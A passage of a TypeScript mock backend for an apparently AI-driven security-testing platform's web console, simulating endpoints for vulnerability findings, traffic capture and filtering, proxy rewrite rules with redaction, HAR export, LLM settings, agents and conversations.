      if (!mockFindingNotes[f.id]) mockFindingNotes[f.id] = [];
      const notes = mockFindingNotes[f.id];
      const nowIso = new Date().toISOString();
      const numFid = mockNumericFindingId(f.id);
      if (typeof b.status === "string" && b.status !== f.status) {
        const from = f.status;
        f.status = b.status as typeof f.status;
        f.last_status_updated_at = nowIso;
        f.last_status_updated_by = "王越";
        f.last_status_updated_role = "admin";
        notes.push({
          id: ++mockNextNoteId,
          finding_id: numFid,
          entry_type: "event",
          event_kind: "status_changed",
          body: "",
          metadata: { from, to: f.status },
          author_id: "u-sec-2",
          author_name: "王越",
          author_role: "admin",
          created_at: nowIso,
        });
      }
      if (typeof b.severity === "string" && b.severity !== f.severity) {
        const from = f.severity;
        f.severity = b.severity as typeof f.severity;
        notes.push({
          id: ++mockNextNoteId,
          finding_id: numFid,
          entry_type: "event",
          event_kind: "severity_changed",
          body: "",
          metadata: { from, to: f.severity },
          author_id: "u-sec-2",
          author_name: "王越",
          author_role: "admin",
          created_at: nowIso,
        });
      }
      if (typeof b.name === "string") f.name = b.name;
      if (typeof b.vulnclass === "string") f.vulnclass = b.vulnclass;
      if ("assignee_id" in b) {
        const nextAssignee = b.assignee_id ? mockAssignees.find((u) => u.id === b.assignee_id) : undefined;
        f.assignee_id = nextAssignee?.id;
        f.assignee_name = nextAssignee?.display_name;
        f.assignee_username = nextAssignee?.username;
        notes.push({
          id: ++mockNextNoteId,
          finding_id: numFid,
          entry_type: "event",
          event_kind: "assignee_changed",
          body: "",
          metadata: { to_name: nextAssignee?.display_name ?? "" },
          author_id: "u-sec-2",
          author_name: "王越",
          author_role: "admin",
          created_at: nowIso,
        });
      }
      if ("sla_due_at" in b) {
        f.sla_due_at = typeof b.sla_due_at === "string" && b.sla_due_at ? b.sla_due_at : undefined;
        notes.push({
          id: ++mockNextNoteId,
          finding_id: numFid,
          entry_type: "event",
          event_kind: "sla_changed",
          body: "",
          metadata: { to: f.sla_due_at ?? "" },
          author_id: "u-sec-2",
          author_name: "王越",
          author_role: "admin",
          created_at: nowIso,
        });
      }
      if ("risk_accepted_until" in b) {
        f.risk_accepted_until =
          typeof b.risk_accepted_until === "string" && b.risk_accepted_until ? b.risk_accepted_until : undefined;
      }
      if ("duplicate_of" in b) {
        f.duplicate_of = typeof b.duplicate_of === "string" && b.duplicate_of ? b.duplicate_of : undefined;
        const dupTarget = f.duplicate_of ? mockFindings.find((x) => x.id === f.duplicate_of) : undefined;
        f.duplicate_of_name = dupTarget?.name || dupTarget?.vulnclass;
      }
      if (typeof b.note === "string" && b.note.trim()) {
        notes.push({
          id: ++mockNextNoteId,
          finding_id: numFid,
          entry_type: "note",
          body: b.note.trim(),
          author_id: "u-sec-2",
          author_name: "王越",
          author_role: "admin",
          created_at: nowIso,
        });
      }
    }
    const contextTaskId = q.get("context_task");
    const contextTask = contextTaskId ? mockTasks.find((item) => item.id === contextTaskId) : undefined;
    const inherited = !!(
      contextTask &&
      f.task_id &&
      f.task_id !== contextTask.id &&
      contextTask.source_task_ids?.includes(f.task_id)
    );
    return {
      ...f,
      finding_id: f.id,
      traffic_count: mockTrafficCount(f.id),
      ...(inherited ? { inherited: true, source_task_id: f.task_id } : {}),
    };
  }
  if (path === "/exploration/findings") {
    // finding_id=id：真后端用独立表行 id 作为状态/详情句柄,mock 里用自身 id 顶上。
    // report 仅详情接口返回,列表剥掉(与后端一致)。
    const withFid = (f: (typeof mockFindings)[number]) => ({
      ...f,
      report: undefined,
      finding_id: f.id,
      traffic_count: mockTrafficCount(f.id),
    });
    if (task) {
      const owner = mockTasks.find((item) => item.id === task);
      const sources = new Set(owner?.source_task_ids ?? []);
      return mockFindings
        .filter((f) => f.task_id === task || (!!f.task_id && sources.has(f.task_id)))
        .map((f) => ({
          ...withFid(f),
          ...(f.task_id !== task ? { inherited: true, source_task_id: f.task_id } : {}),
        }));
    }
    // 全局:带 page/limit → 分页对象;否则裸数组(dashboard)。
    if (!q.has("page") && !q.has("limit")) return mockFindings.map(withFid);
    const sev = { critical: 4, high: 3, medium: 2, low: 1 } as const;
    const list = mockApplyAssetScope(mockFilterFindings(q), q.get("asset_scope"));
    list.sort((a, b) =>
      q.get("sort") === "severity"
        ? sev[b.severity] - sev[a.severity] || +new Date(b.ts) - +new Date(a.ts)
        : +new Date(b.ts) - +new Date(a.ts),
    );
    const rawPage = Number(q.get("page") ?? 1);
    const rawPageSize = Number(q.get("limit") ?? 20);
    const page = Number.isFinite(rawPage) && rawPage > 0 ? Math.floor(rawPage) : 1;
    const pageSize = Number.isFinite(rawPageSize) && rawPageSize > 0 ? Math.min(200, Math.floor(rawPageSize)) : 20;
    return {
      items: list.slice((page - 1) * pageSize, page * pageSize).map(withFid),
      total: list.length,
      page,
      page_size: pageSize,
    };
  }
  if (path === "/exploration/intents") {
    if (q.has("page")) {
      const before = Number(q.get("before") ?? 0);
      const limit = Math.max(1, Number(q.get("limit") ?? 300));
      let list = mockIntents;
      if (before > 0) list = list.filter((intent) => Number(intent.id.replace(/\D/g, "") || intent.id) < before);
      return { items: list.slice(0, limit), has_more: list.length > limit };
    }
    return mockIntents;
  }
  if (path === "/exploration/tokens") {
    const selectedTask = task ? mockTasks.find((item) => item.id === task) : undefined;
    return {
      workers: D.tokenWorkers,
      sessions: D.tokenSessions,
      total: selectedTask?.tokens ?? D.tokenTotal,
    };
  }
  if (path === "/exploration/graph") return D.explorationGraph;
  // 播报板:和后端 /exploration/nodes 同语义 —— 按创建顺序(mock 里用 ts + id)分页,
  // 并带上这一页涉及的边与边另一端的节点。
  if (path === "/exploration/nodes") {
    const all = D.explorationGraph.nodes;
    const kinds = new Set((q.get("kind") ?? "").split(",").filter(Boolean));
    const states = new Set((q.get("state") ?? "").split(",").filter(Boolean));
    const needle = (q.get("q") ?? "").trim().toLowerCase();
    const asc = q.get("order") === "asc";
    const page = Math.max(1, Number(q.get("page") ?? 1));
    const size = Math.min(200, Math.max(1, Number(q.get("size") ?? 20)));
    const rank = (id: string) => all.findIndex((n) => n.id === id);
    const matched = all
      .filter((n) => (kinds.size === 0 || kinds.has(n.type)) && (states.size === 0 || states.has(n.state)))
      .filter(
        (n) =>
          !needle ||
          // 内容 / 来源 / 节点 id 任一命中即可(id 兼容「#41」写法)。
          `${n.payload ?? ""} ${n.origin} ${n.id}`.toLowerCase().includes(needle.replace(/^#/, "")),
      )
      .sort((a, b) => {
        const d = Date.parse(a.ts) - Date.parse(b.ts) || rank(a.id) - rank(b.id);
        return asc ? d : -d;
      });
    const items = matched.slice((page - 1) * size, page * size);
    const onPage = new Set(items.map((n) => n.id));
    const edges = D.explorationGraph.edges.filter((e) => onPage.has(e.src) || onPage.has(e.dst));
    const refs: Record<string, (typeof all)[number]> = {};
    for (const e of edges) {
      for (const id of [e.src, e.dst]) {
        if (onPage.has(id) || refs[id]) continue;
        const node = all.find((n) => n.id === id);
        if (node) refs[id] = node;
      }
    }
    // 顺带带上本页节点(含邻居)锚定的资产,供展开时展示。
    const assets: Record<string, ReturnType<typeof D.nodeAssetsFor>> = {};
    for (const id of new Set([...onPage, ...Object.keys(refs)])) {
      const anchored = D.nodeAssetsFor(id);
      if (anchored.length > 0) assets[id] = anchored;
    }
    return { items, total: matched.length, page, size, edges, refs, assets };
  }
  if (path === "/exploration/activity" && seg.length === 2) {
    const since = Number(q.get("since") ?? 0);
    const limit = Math.max(1, Number(q.get("limit") ?? 300));
    const items = mockActivity.filter((item) => item.seq > since).slice(0, limit);
    return { items, cursor: items.length ? items[items.length - 1].seq : since };
  }
  if (seg[0] === "exploration" && seg[1] === "activity" && seg.length === 3) {
    const a = mockActivity.find((x) => x.seq === Number(seg[2]));
    return { detail: a?.detail ?? a?.summary ?? "" };
  }
  if (path === "/tokens/daily") return D.dailyTokens;
  if (path === "/tokens/conversations") return D.convTokens;

  // ── traffic / audit / settings ──
  if (path === "/audit") return D.audit;
  if (path === "/traffic" && m === "DELETE") return { deleted: 0 };
  if (path === "/traffic/hosts" && m === "DELETE") return { deleted: (b.hosts as unknown[])?.length ?? 0 };
  if (path === "/traffic/hosts") return { hosts: D.trafficHosts };
  const redactMockRewriteRule = (r: ProxyRewriteRule): ProxyRewriteRule => {
    const sensitive = isSensitiveRewriteRule(r);
    return {
      ...r,
      sensitive,
      has_match_pattern: Boolean(r.match_pattern),
      has_replace_value: Boolean(r.replace_value),
      match_pattern: sensitive ? "" : r.match_pattern,
      replace_value: sensitive ? "" : r.replace_value,
      masked_summary: sensitive ? formatRewriteMatchSummary(r, false) : undefined,
    };
  };
  if (path === "/traffic/rewrite-rules" && m === "GET") {
    const active = mockGlobalRewriteRules.filter((r) => r.enabled).length;
    return {
      rules: [...mockGlobalRewriteRules]
        .sort((a, b2) => a.priority - b2.priority || a.id - b2.id)
        .map(redactMockRewriteRule),
      traffic_capture: mockSettings.traffic_capture,
      active_rewrite_rules: active,
    };
  }
  if (path === "/traffic/rewrite-rules" && m === "POST") {
    const now = new Date().toISOString();
    const created: ProxyRewriteRule = sanitizeRewriteRuleFields({
      id: ++mockRewriteNextId,
      name: String(b.name ?? ""),
      priority: Number(b.priority ?? 100),
      enabled: b.enabled !== false,
      scope_type: String(b.scope_type ?? "exact_host") as ProxyRewriteRule["scope_type"],
      scope_pattern: String(b.scope_pattern ?? ""),
      methods: Array.isArray(b.methods) ? (b.methods as string[]) : [],
      section: String(b.section ?? "request_header") as ProxyRewriteRule["section"],
      action: String(b.action ?? "set") as ProxyRewriteRule["action"],
      match_key: String(b.match_key ?? ""),
      match_mode: String(b.match_mode ?? "string") as ProxyRewriteRule["match_mode"],
      match_pattern: String(b.match_pattern ?? ""),
      replace_value: String(b.replace_value ?? ""),
      created_at: now,
      updated_at: now,
    });
    mockGlobalRewriteRules.push(created);
    return redactMockRewriteRule(created);
  }
  if (path === "/traffic/rewrite-rules/reorder" && m === "POST") {
    const ids = Array.isArray(b.ids) ? (b.ids as number[]) : [];
    ids.forEach((id, idx) => {
      const rule = mockGlobalRewriteRules.find((r) => r.id === id);
      if (rule) rule.priority = (idx + 1) * 10;
    });
    mockGlobalRewriteRules.sort((a, b2) => a.priority - b2.priority || a.id - b2.id);
    return { ok: true, rules: mockGlobalRewriteRules.map(redactMockRewriteRule) };
  }
  if (seg[0] === "traffic" && seg[1] === "rewrite-rules" && seg.length === 4 && seg[3] === "toggle" && m === "POST") {
    const id = Number(seg[2]);
    const rule = mockGlobalRewriteRules.find((r) => r.id === id);
    if (rule) rule.enabled = Boolean(b.enabled);
    return { ok: true, enabled: Boolean(b.enabled) };
  }
  if (seg[0] === "traffic" && seg[1] === "rewrite-rules" && seg.length === 4 && seg[3] === "reveal" && m === "POST") {
    const id = Number(seg[2]);
    const rule = mockGlobalRewriteRules.find((r) => r.id === id);
    if (!rule) return { error: "not found" };
    return { id: rule.id, match_pattern: rule.match_pattern, replace_value: rule.replace_value };
  }
  if (seg[0] === "traffic" && seg[1] === "rewrite-rules" && seg.length === 3 && m === "PUT") {
    const id = Number(seg[2]);
    const idx = mockGlobalRewriteRules.findIndex((r) => r.id === id);
    if (idx >= 0) {
      const existing = mockGlobalRewriteRules[idx];
      const nextSection = String(b.section ?? existing.section) as ProxyRewriteRule["section"];
      const nextAction = String(b.action ?? existing.action) as ProxyRewriteRule["action"];
      const updated = sanitizeRewriteRuleFields({
        ...existing,
        ...b,
        section: nextSection,
        action: nextAction,
        match_pattern:
          b.match_pattern !== undefined
            ? String(b.match_pattern)
            : nextSection === existing.section
              ? existing.match_pattern
              : "",
        replace_value:
          b.replace_value !== undefined
            ? String(b.replace_value)
            : nextSection === existing.section
              ? existing.replace_value
              : "",
        id,
        updated_at: new Date().toISOString(),
      });
      mockGlobalRewriteRules[idx] = updated;
      return redactMockRewriteRule(updated);
    }
    return { error: "not found" };
  }
  if (seg[0] === "traffic" && seg[1] === "rewrite-rules" && seg.length === 3 && m === "DELETE") {
    const id = Number(seg[2]);
    const idx = mockGlobalRewriteRules.findIndex((r) => r.id === id);
    if (idx >= 0) mockGlobalRewriteRules.splice(idx, 1);
    return { deleted: idx >= 0 };
  }
  if (seg[0] === "tasks" && seg[2] === "rewrite-rules") {
    const taskId = Number(seg[1]);
    if (!mockTaskRewriteRules.has(taskId)) mockTaskRewriteRules.set(taskId, []);
    const list = mockTaskRewriteRules.get(taskId)!;
    if (seg.length === 3 && m === "GET") {
      return {
        rules: [...list].sort((a, b2) => a.priority - b2.priority || a.id - b2.id).map(redactMockRewriteRule),
      };
    }
    if (seg.length === 3 && m === "POST") {
      const now = new Date().toISOString();
      const created: ProxyRewriteRule = sanitizeRewriteRuleFields({
        id: ++mockRewriteNextId,
        task_id: taskId,
        name: String(b.name ?? ""),
        priority: Number(b.priority ?? (list.length + 1) * 10),
        enabled: b.enabled !== false,
        scope_type: String(b.scope_type ?? "exact_host") as ProxyRewriteRule["scope_type"],
        scope_pattern: String(b.scope_pattern ?? ""),
        methods: Array.isArray(b.methods) ? (b.methods as string[]) : [],
        section: String(b.section ?? "request_header") as ProxyRewriteRule["section"],
        action: String(b.action ?? "set") as ProxyRewriteRule["action"],
        match_key: String(b.match_key ?? ""),
        match_mode: String(b.match_mode ?? "string") as ProxyRewriteRule["match_mode"],
        match_pattern: String(b.match_pattern ?? ""),
        replace_value: String(b.replace_value ?? ""),
        created_at: now,
        updated_at: now,
      });
      list.push(created);
      return redactMockRewriteRule(created);
    }
    if (seg.length === 4 && seg[3] === "reorder" && m === "POST") {
      const ids = Array.isArray(b.ids) ? (b.ids as number[]) : [];
      ids.forEach((id, idx) => {
        const rule = list.find((r) => r.id === id);
        if (rule) rule.priority = (idx + 1) * 10;
      });
      list.sort((a, b2) => a.priority - b2.priority || a.id - b2.id);
      return { ok: true, rules: list.map(redactMockRewriteRule) };
    }
    if (seg.length === 5 && seg[4] === "toggle" && m === "POST") {
      const rid = Number(seg[3]);
      const rule = list.find((r) => r.id === rid);
      if (rule) rule.enabled = Boolean(b.enabled);
      return { ok: true, enabled: Boolean(b.enabled) };
    }
    if (seg.length === 5 && seg[4] === "reveal" && m === "POST") {
      const rid = Number(seg[3]);
      const rule = list.find((r) => r.id === rid);
      if (!rule) return { error: "not found" };
      return { id: rule.id, match_pattern: rule.match_pattern, replace_value: rule.replace_value };
    }
    if (seg.length === 4 && m === "PUT") {
      const rid = Number(seg[3]);
      const idx = list.findIndex((r) => r.id === rid);
      if (idx >= 0) {
        const existing = list[idx];
        const nextSection = String(b.section ?? existing.section) as ProxyRewriteRule["section"];
        const nextAction = String(b.action ?? existing.action) as ProxyRewriteRule["action"];
        const updated = sanitizeRewriteRuleFields({
          ...existing,
          ...b,
          section: nextSection,
          action: nextAction,
          match_pattern:
            b.match_pattern !== undefined
              ? String(b.match_pattern)
              : nextSection === existing.section
                ? existing.match_pattern
                : "",
          replace_value:
            b.replace_value !== undefined
              ? String(b.replace_value)
              : nextSection === existing.section
                ? existing.replace_value
                : "",
          id: rid,
          task_id: taskId,
          updated_at: new Date().toISOString(),
        });
        list[idx] = updated;
        return redactMockRewriteRule(updated);
      }
      return { error: "not found" };
    }
    if (seg.length === 4 && m === "DELETE") {
      const rid = Number(seg[3]);
      const idx = list.findIndex((r) => r.id === rid);
      if (idx >= 0) list.splice(idx, 1);
      return { deleted: idx >= 0 };
    }
  }
  if (path === "/traffic/presets" && m === "GET") {
    return {
      presets: structuredClone(
        mockTrafficPresets.filter((p) => p.builtin || p.visibility === "shared" || p.owner === mockAdminUser.id),
      ),
    };
  }
  if (path.startsWith("/traffic/repeater")) {
    return handleMockRepeater(m, path, b);
  }
  if (path === "/traffic/presets" && m === "POST") {
    const name = String(b.name ?? "").trim();
    if (!name) throw new Error("name is required");
    const nkey = name.toLowerCase();
    const rawVis = String(b.visibility ?? "private")
      .trim()
      .toLowerCase();
    const visibility: TrafficFilterPresetVisibility = rawVis === "shared" ? "shared" : "private";
    const conflicts = mockTrafficPresets.some((p) => {
      if (p.name.toLowerCase() !== nkey) return false;
      if (p.builtin) return true;
      if (p.owner === mockAdminUser.id) return true;
      if (visibility === "shared" && p.visibility === "shared") return true;
      return false;
    });
    if (conflicts) {
      throw new Error("预设名称已存在");
    }
    const ts = new Date().toISOString();
    const created: TrafficFilterPreset = {
      id: nextMockTrafficPresetId++,
      name,
      description: String(b.description ?? "").trim(),
      builtin: false,
      owner: mockAdminUser.id,
      visibility,
      filters: (b.filters as TrafficFilterConfig) ?? {},
      created_at: ts,
      updated_at: ts,
    };
    mockTrafficPresets.push(created);
    return structuredClone(created);
  }
  if (seg[0] === "traffic" && seg[1] === "presets" && seg.length === 3) {
    const id = Number(seg[2]);
    const idx = mockTrafficPresets.findIndex((p) => p.id === id);
    if (idx < 0) throw new Error("traffic filter preset not found");
    if (mockTrafficPresets[idx].builtin) throw new Error("内置预设不可修改或删除，可复制后自定义");
    if (mockTrafficPresets[idx].owner !== mockAdminUser.id) {
      if (mockTrafficPresets[idx].visibility === "private") throw new Error("traffic filter preset not found");
      throw new Error("无权修改或删除他人的共享预设");
    }
    if (m === "PATCH") {
      const nextVis: TrafficFilterPresetVisibility =
        b.visibility !== undefined
          ? String(b.visibility).trim().toLowerCase() === "shared"
            ? "shared"
            : "private"
          : mockTrafficPresets[idx].visibility;
      const nextName = b.name !== undefined ? String(b.name).trim() : mockTrafficPresets[idx].name;
      if (!nextName) throw new Error("name is required");
      const nkey = nextName.toLowerCase();
      const conflicts = mockTrafficPresets.some((p) => {
        if (p.id === id || p.name.toLowerCase() !== nkey) return false;
        if (p.builtin) return true;
        if (p.owner === mockAdminUser.id) return true;
        if (nextVis === "shared" && p.visibility === "shared") return true;
        return false;
      });
      if (conflicts) {
        throw new Error("预设名称已存在");
      }
      mockTrafficPresets[idx].name = nextName;
      if (b.description !== undefined) mockTrafficPresets[idx].description = String(b.description).trim();
      mockTrafficPresets[idx].visibility = nextVis;
      if (b.filters !== undefined) mockTrafficPresets[idx].filters = b.filters as TrafficFilterConfig;
      mockTrafficPresets[idx].updated_at = new Date().toISOString();
      return structuredClone(mockTrafficPresets[idx]);
    }
    if (m === "DELETE") {
      mockTrafficPresets.splice(idx, 1);
      return { deleted: id };
    }
  }
  if (path === "/traffic" || (path === "/traffic/query" && m === "POST")) {
    const isPost = path === "/traffic/query" && m === "POST";
    const readStr = (key: string) => (isPost ? String(b[key] ?? "") : (q.get(key) ?? ""));
    const readBool = (key: string) =>
      isPost ? Boolean(b[key]) : ["1", "true"].includes((q.get(key) ?? "").toLowerCase());
    const readList = (key: string, lower = false) => {
      const raw = isPost
        ? Array.isArray(b[key])
          ? (b[key] as unknown[]).map((x) => String(x ?? ""))
          : []
        : q.getAll(key);
      return raw
        .flatMap((x) => x.split(","))
        .map((x) => (lower ? x.trim().toLowerCase() : x.trim()))
        .filter(Boolean);
    };

    const all = D.traffic.exchanges ?? [];
    const hostNeedle = readStr("host").trim().toLowerCase();
    const methodNeedle = readStr("method").trim().toUpperCase();
    const pathNeedle = readStr("path").trim().toLowerCase();
    const qNeedle = readStr("q").trim().toLowerCase();
    const bodyNeedle = readStr("body").trim().toLowerCase();
    const statusNeedle = readStr("status").trim().toLowerCase();
    const mimes = readList("mime");
    const hideStatic = readBool("hide_static");
    const inScope = readBool("in_scope");
    const excludeHosts = readList("exclude_host", true);
    const excludePaths = readList("exclude_path", true);
    const excludeStatus = readList("exclude_status");
    const excludeMimes = readList("exclude_mime");

    const filtered = all.filter((item) => {
      if (hostNeedle && !item.host.toLowerCase().includes(hostNeedle)) return false;
      if (methodNeedle && item.method.toUpperCase() !== methodNeedle) return false;
      if (pathNeedle && !item.url.toLowerCase().includes(pathNeedle)) return false;
      if (statusNeedle && !mockMatchesStatus(item.status, statusNeedle)) return false;
      if (
        qNeedle &&
        !`${item.host} ${item.method} ${item.url} ${item.content_type} ${item.status}`.toLowerCase().includes(qNeedle)
      ) {
        return false;
      }
      if (bodyNeedle) {
        const corpus = `${item.host} ${item.url} ${item.content_type}`.toLowerCase();
        if (!corpus.includes(bodyNeedle)) return false;
      }
      if (mimes.length > 0 && !mimes.some((tok) => mockMatchesMime(item.content_type, tok))) return false;
      if (
        hideStatic &&
        (mockMatchesMime(item.content_type, "image") ||
          mockMatchesMime(item.content_type, "css") ||
          mockMatchesMime(item.content_type, "font") ||
          mockMatchesMime(item.content_type, "media"))
      ) {
        return false;
      }
      if (inScope && !item.host.toLowerCase().endsWith("acme.com")) return false;
      if (excludeHosts.some((eh) => item.host.toLowerCase().includes(eh))) return false;
      if (excludePaths.some((ep) => item.url.toLowerCase().includes(ep))) return false;
      if (excludeStatus.some((es) => mockMatchesStatus(item.status, es))) return false;
      if (excludeMimes.some((em) => mockMatchesMime(item.content_type, em))) return false;
      return true;
    });
    const page = isPost ? Number(b.page ?? 0) || 0 : Number(q.get("page") ?? "0") || 0;
    const size = isPost ? Number(b.size ?? 50) || 50 : Number(q.get("size") ?? "50") || 50;
    return {
      ...D.traffic,
      enabled: mockSettings.traffic_capture,
      active_rewrite_rules: mockGlobalRewriteRules.filter((r) => r.enabled).length,
      total: filtered.length,
      page,
      size,
      exchanges: filtered.slice(page * size, page * size + size),
    };
  }
  if (path === "/traffic/exchange") return D.trafficDetail;
  if (path === "/traffic/export/har" && m === "POST") {
    const rawIds = Array.isArray(b.ids)
      ? (b.ids as unknown[]).filter((id): id is string => typeof id === "string")
      : [];
    const seen = new Set<string>();
    const ids: string[] = [];
    for (const raw of rawIds) {
      const id = raw.trim();
      if (!id || seen.has(id)) continue;
      seen.add(id);
      ids.push(id);
    }
    if (ids.length === 0) throw new Error("请选择至少一条流量记录");
    const isBinaryMime = (ct: string) =>
      /^(?:image\/|audio\/|video\/|font\/|application\/(?:octet-stream|pdf|zip|gzip|x-gzip|x-tar|x-7z-compressed|x-rar|x-msdownload|msword|vnd\.ms-|vnd\.openxmlformats-officedocument\.|protobuf|x-protobuf|grpc|msgpack|cbor|bson|wasm))/i.test(
        ct.split(";")[0]?.trim() ?? "",
      );
    let omittedBodies = 0;
    const matched = ids.map((id) => mockExchangeById.get(id)).filter((e): e is NonNullable<typeof e> => Boolean(e));
    if (matched.length === 0) throw new Error("未找到可导出的流量记录");
    const entries = matched.map((e) => {
      const mimeType = e.content_type || "application/octet-stream";
      const binaryResp = e.resp_len > 0 && isBinaryMime(mimeType);
      const omitComment = "Body omitted from redacted HAR export: binary content cannot be reliably redacted";
      if (binaryResp) omittedBodies += 1;
      return {
        startedDateTime: new Date(e.ts).toISOString(),
        time: 0,
        request: {
          method: e.method,
          url: redactUrl(e.url),
          httpVersion: "HTTP/1.1",
          cookies: [],
          headers: [{ name: "Host", value: e.host }],
          queryString: [],
          headersSize: -1,
          bodySize: 0,
        },
        response: {
          status: e.status,
          statusText: "",
          httpVersion: "HTTP/1.1",
          cookies: [],
          headers: [{ name: "Content-Type", value: mimeType }],
          content: binaryResp
            ? {
                size: e.resp_len,
                mimeType,
                comment: omitComment,
              }
            : {
                size: e.resp_len,
                mimeType,
                text: redactBody(D.trafficDetail.resp, e.content_type),
              },
          redirectURL: "",
          headersSize: -1,
          bodySize: e.resp_len,
        },
        cache: {},
        timings: { send: 0, wait: 0, receive: 0 },
        ...(binaryResp ? { comment: `response ${omitComment}` } : {}),
      };
    });
    return {
      log: {
        version: "1.2",
        creator: { name: "ARTEX", version: "1.0" },
        entries,
        ...(omittedBodies > 0
          ? {
              comment: `Default redaction omitted ${omittedBodies} body(ies) that were binary, exceeded the safe redaction limit, or could not be reliably parsed; see entry comments for details.`,
            }
          : {}),
      },
    };
  }
  if (path === "/settings" && m === "GET") {
    return {
      ...mockSettings,
      active_rewrite_rules: mockGlobalRewriteRules.filter((r) => r.enabled).length,
    };
  }
  if (path === "/settings" && m === "PUT") {
    Object.assign(mockSettings, b);
    return {
      ...mockSettings,
      active_rewrite_rules: mockGlobalRewriteRules.filter((r) => r.enabled).length,
    };
  }
  if (path === "/settings/web-search/test") return { ok: true, count: 5, backend: D.settings.web_search_backend };
  if (path === "/settings/python/detect") return { python_interpreter: "/usr/bin/python3" };
  if (path === "/chat")
    return { reply: "（demo）我已把该建议注入为一条高优意图，work agent 会尽快执行。", mode: "hint" };
  if (path === "/gc") return { removed: 0 };

  // ── 工具执行历史 ──
  if (path === "/commands" && m === "GET") return { commands: D.commandRecords, total: D.commandRecords.length };
  if (path === "/commands/stats" && m === "GET") {
    const tally = new Map<string, { tool: string; total: number; errors: number }>();
    for (const c of D.commandRecords) {
      const tool = c.tool || "-";
      const s = tally.get(tool) ?? { tool, total: 0, errors: 0 };
      s.total++;
      if (c.is_error) s.errors++;
      tally.set(tool, s);
    }
    return { stats: [...tally.values()].sort((a, b) => b.total - a.total || a.tool.localeCompare(b.tool)) };
  }

  // ── LLM ──
  if (path === "/llm/records" && m === "GET") {
    const rawTask = (q.get("task") ?? "").trim();
    const unassigned = q.get("unassigned") === "true" || q.get("unassigned") === "1" || rawTask === "unassigned";
    const filtered = mockLLMRecords.filter((record) => {
      if (unassigned) return !record.task_id;
      if (rawTask) return record.task_id === rawTask;
      return true;
    });
    return { records: filtered, total: filtered.length };
  }
  if (path === "/llm/records" && m === "DELETE") {
    const rawTask = (q.get("task") ?? "").trim();
    const unassigned = q.get("unassigned") === "true" || q.get("unassigned") === "1" || rawTask === "unassigned";
    let deleted = 0;
    for (let i = mockLLMRecords.length - 1; i >= 0; i--) {
      const match = unassigned ? !mockLLMRecords[i].task_id : rawTask !== "" && mockLLMRecords[i].task_id === rawTask;
      if (match) {
        mockLLMRecords.splice(i, 1);
        deleted++;
      }
    }
    return { deleted };
  }
  if (path === "/llm/records/tasks") {
    const counts = new Map<string, number>();
    for (const record of mockLLMRecords) {
      const key = record.task_id || "unassigned";
      counts.set(key, (counts.get(key) ?? 0) + 1);
    }
    return { tasks: [...counts].map(([task_id, count]) => ({ task_id, count })) };
  }
  if (seg[0] === "llm" && seg[1] === "records" && seg.length === 3 && m === "GET") {
    return D.llmRecordDetail(Number(seg[2]), mockLLMRecords);
  }
  if (path === "/llm" && m === "GET") return D.llmConfig;
  if (path === "/llm" && m === "POST") return { ok: true };
  if (path === "/llm/test")
    return { ok: true, latency_ms: 128, model: String(b.model ?? "claude-opus-4-8"), reply: "OK" };
  if (path === "/llm/profiles" && m === "GET") return { profiles: D.llmProfiles };
  if (path === "/llm/profiles" && m === "POST") return { id: Number(b.id) || 3 };
  if (path === "/llm/profiles/active") return { ok: true };
  if (path === "/llm/pool" && m === "GET") return D.llmPool;
  if (path === "/llm/pool/reset")
    return { ...D.llmPool, chain: D.llmPool.chain.map((c) => ({ ...c, state: "ok", fails: 0, cooldown_secs: 0 })) };
  if (seg[0] === "llm" && seg[1] === "profiles" && seg.length === 3 && m === "DELETE")
    return { deleted: Number(seg[2]) };

  // ── agents ──
  if (path === "/agents" && m === "GET") return { agents: D.agents };
  if (path === "/agents" && m === "POST")
    return {
      id: "9",
      key: String(b.key ?? "custom"),
      name: String(b.name ?? ""),
      role: "custom",
      builtin: false,
      enabled: true,
    };
  if (seg[0] === "agents" && seg.length === 2 && m === "GET") return D.agentDetail(seg[1]);
  if (seg[0] === "agents" && seg[2] === "triggers" && m === "GET") return { triggers: [] };
  if (seg[0] === "agents" && seg[2] === "prompts") return { versions: D.agentDetail(seg[1]).versions };
  if (seg[0] === "agents" && seg[2] === "variables") return { variables: D.agentDetail(seg[1]).variables };
  if (seg[0] === "agents" && seg[2] === "prompt" && seg[3] === "preview")
    return { rendered: String(b.template ?? "").replace(/\{\{\.(\w+)\}\}/g, "«$1»") };
  if (seg[0] === "agents" && seg[2] === "visibility" && m === "GET") return D.agentDetail(seg[1]).visibility;

  // ── conversations ──
  if (path === "/conversations" && m === "GET") {
    sortMockConversations();
    return {
      conversations: structuredClone(
        mockConversations.map((conversation) => ({
          ...conversation,
          running: mockRetests.some(
            (item) => item.conversation_id === conversation.id && ["pending", "running"].includes(item.status),
          ),
        })),
      ),
    };
  }
  if (path === "/conversations" && m === "POST") {
    const now = new Date().toISOString();
    const title = String(b.title ?? "").trim() || "新对话";
    const conversation: Conversation = {
      id: mockConversations.reduce((max, item) => Math.max(max, item.id), 0) + 1,
      agent_key: String(b.agent_key ?? "mainagent"),
      title,
      llm_profile_id: typeof b.llm_profile_id === "number" ? b.llm_profile_id : undefined,
      pinned: false,
      created_at: now,
      updated_at: now,
    };
    mockConversations.unshift(conversation);
    return structuredClone(conversation);
  }
  if (seg[0] === "conversations" && seg.length === 2 && m === "PATCH") {
    const conversation = mockConversations.find((item) => item.id === Number(seg[1]));
    if (!conversation) return {};
    if (typeof b.title === "string") conversation.title = b.title.trim();
    if (typeof b.pinned === "boolean") {
      conversation.pinned = b.pinned;
      conversation.pinned_at = b.pinned ? (conversation.pinned_at ?? new Date().toISOString()) : null;
    }
    conversation.updated_at = new Date().toISOString();
    sortMockConversations();
    return structuredClone(conversation);
  }
  if (seg[0] === "conversations" && seg.length === 2 && m === "DELETE") {
    const id = Number(seg[1]);
    stopMockRetest(id);
    const index = mockConversations.findIndex((item) => item.id === id);
    if (index >= 0) mockConversations.splice(index, 1);
    for (const retest of mockRetests) if (retest.conversation_id === id) retest.conversation_id = null;
    return { deleted: id };
  }
  if (path === "/conversations/delete/batch" && m === "POST") {
    const ids = Array.isArray(b.ids)
      ? [...new Set(b.ids.map(Number).filter((id) => Number.isInteger(id) && id > 0))]
      : [];
    const items = ids.map((id) => {
      const index = mockConversations.findIndex((item) => item.id === id);
      if (index < 0) return { id, ok: false, error: "conversation not found" };
      mockConversations.splice(index, 1);
      stopMockRetest(id);
      for (const retest of mockRetests) if (retest.conversation_id === id) retest.conversation_id = null;
      return { id, ok: true };
    });
    return { items };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && seg.length === 3 && m === "GET") {
